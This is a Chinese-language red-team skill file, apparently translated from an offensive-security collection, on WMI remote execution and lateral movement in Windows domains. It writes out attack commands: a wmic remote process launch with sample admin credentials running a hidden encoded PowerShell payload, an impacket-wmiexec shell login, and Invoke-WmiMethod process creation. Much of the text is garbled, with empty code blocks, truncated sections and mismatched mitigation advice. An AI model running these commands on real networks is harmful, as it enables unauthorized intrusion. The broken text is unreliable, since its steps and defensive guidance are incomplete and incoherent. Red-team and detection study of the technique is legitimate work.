---
name: wmi-execution
title: Windows Management Instrumentation (WMI) 执行
description: 利用 Windows Management Instrumentation (WMI) 执行恶意 Payload、建立横向移动，并在 Active Directory 环境中隐蔽地执行命令，而无需将二进制文件落盘，也不依赖传统的服务创建（PsExec）机制。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [execution, wmi, lateral-movement, fileless, red-teaming, wmic, powershell]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/execution/wmi-execution/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Windows Management Instrumentation (WMI) 执行

## 使用场景
- 当开展红队行动并需要远程 工作流程

### 阶段 1：理解 WMI（概念）

```text
# 概念：```

### 阶段 2：通过 WMIC 实现远程代码执行（内置二进制）

```bash
# 概念：1. 在远程系统上执行命令 wmic /node:10.0.0.100 /user:CORP\Admin /password:Spring2023! process call create "cmd.exe /c powershell.exe -nop -w hidden -enc JABzAD0ATg..."

# 2. 关键优势 ```

### 阶段 3：交互式 WMI Shell（Impacket-Wmiexec）

```bash
# 概念：1. 连接 impacket-wmiexec CORP/Admin:'Spring2023!'@10.0.0.100

# 2. 探索 ```

### 阶段 4：通过 PowerShell 使用 WMI（CIM Cmdlets）

```powershell
# 概念：1. 执行 Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c calc.exe' -ComputerName 10.10.0.100
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify Target Host & Valid Administrator Credentials ] --> B[Attempt WMI connection ]
    B --> C{Does host neatly accept DCOM ?}
    C -->|Yes| D[Execute ]
    C -->|No| E[Firewall ]
    D --> F[Assess ]
```


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 🔵 蓝队检测与防御
- **无缝审计 WMI **启用 **网络 关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
红队执行协议：WMI 横向移动 ==================================================
目标基础设施：`FileServer-01`
漏洞：管理员凭据被攻陷
严重程度：高（CVSS 7.5）

描述：
```bash
impacket-wmiexec CORP/ServiceAccount:'Pa$$w0rd'@10.0.1.50
```

影响 ```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化，并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Mitre ATT&CK：[Windows Management Instrumentation](https://attack.mitre.org/techniques/T1047/)
- Impacket WMIExec：[wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- FireEye：[WMI Obfuscation and Defense](https://www.mandiant.com/resources/windows-management-instrumentation-wmi-offense-defense-and-forensics)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/execution/wmi-execution/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
